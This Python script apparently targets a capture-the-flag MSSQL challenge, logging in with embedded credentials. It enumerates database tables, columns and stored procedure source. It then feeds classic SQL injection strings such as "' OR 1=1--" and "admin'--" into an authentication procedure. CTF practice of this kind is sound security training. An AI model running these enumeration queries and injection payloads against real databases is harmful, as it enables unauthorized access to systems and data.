#!/usr/bin/env python3
import os
import sys

import pymssql


HOST = os.environ.get("MSSQL_HOST", "challenges.ringzer0ctf.com")
PORT = int(os.environ.get("MSSQL_PORT", "10361"))
USER = os.environ.get("MSSQL_USER", "worker")
PASSWORD = os.environ.get("MSSQL_PASSWORD", "NorthSec2023!")


def connect(as_dict=True):
    return pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database="god",
        login_timeout=10,
        timeout=20,
        charset="UTF-8",
        as_dict=as_dict,
    )


def run_query(cur, label, sql):
    print(f"\n-- {label} --")
    try:
        cur.execute(sql)
        rows = cur.fetchall()
        if not rows:
            print("(no rows)")
        for row in rows:
            print(repr(row))
    except Exception as exc:
        print(f"ERROR: {exc!r}")


def run_proc(cur, username, password):
    print(f"\n-- EXEC username={username!r} password={password!r} --")
    try:
        cur.execute("EXEC god.dbo.ErrorSQLi @username=%s, @password=%s", (username, password))
        while True:
            try:
                rows = cur.fetchall()
                print("ROWS:", repr(rows))
            except Exception as exc:
                print("FETCH_ERROR:", repr(exc))
            if not cur.nextset():
                break
    except Exception as exc:
        print("EXEC_ERROR:", repr(exc))


def main():
    with connect(as_dict=True) as conn:
        cur = conn.cursor()
        run_query(cur, "current context", "SELECT @@version AS version, DB_NAME() AS db_name, USER_NAME() AS user_name")
        run_query(
            cur,
            "tables",
            """
            SELECT s.name AS schema_name, t.name AS table_name
            FROM sys.tables t JOIN sys.schemas s ON s.schema_id = t.schema_id
            ORDER BY s.name, t.name
            """,
        )
        run_query(
            cur,
            "columns",
            """
            SELECT s.name AS schema_name, t.name AS table_name, c.name AS column_name, TYPE_NAME(c.user_type_id) AS type_name, c.max_length
            FROM sys.tables t
            JOIN sys.schemas s ON s.schema_id = t.schema_id
            JOIN sys.columns c ON c.object_id = t.object_id
            ORDER BY s.name, t.name, c.column_id
            """,
        )
        run_query(
            cur,
            "module definitions",
            """
            SELECT OBJECT_SCHEMA_NAME(m.object_id) AS schema_name,
                   OBJECT_NAME(m.object_id) AS object_name,
                   LEFT(m.definition, 4000) AS definition
            FROM sys.sql_modules m
            WHERE OBJECT_NAME(m.object_id) IN ('ErrorSQLi', 'Authenticate', 'AskGOD')
            ORDER BY object_name
            """,
        )

    with connect(as_dict=False) as conn:
        cur = conn.cursor()
        tests = [
            ("worker", "NorthSec2023!"),
            ("admin", "admin"),
            ("' OR 1=1--", "x"),
            ("admin'--", "x"),
            ("x", "' OR 1=1--"),
            ("x", "x' OR 1=1--"),
            ("x", "x'"),
            ("x'", "x"),
        ]
        for username, password in tests:
            run_proc(cur, username, password)
    return 0


if __name__ == "__main__":
    sys.exit(main())
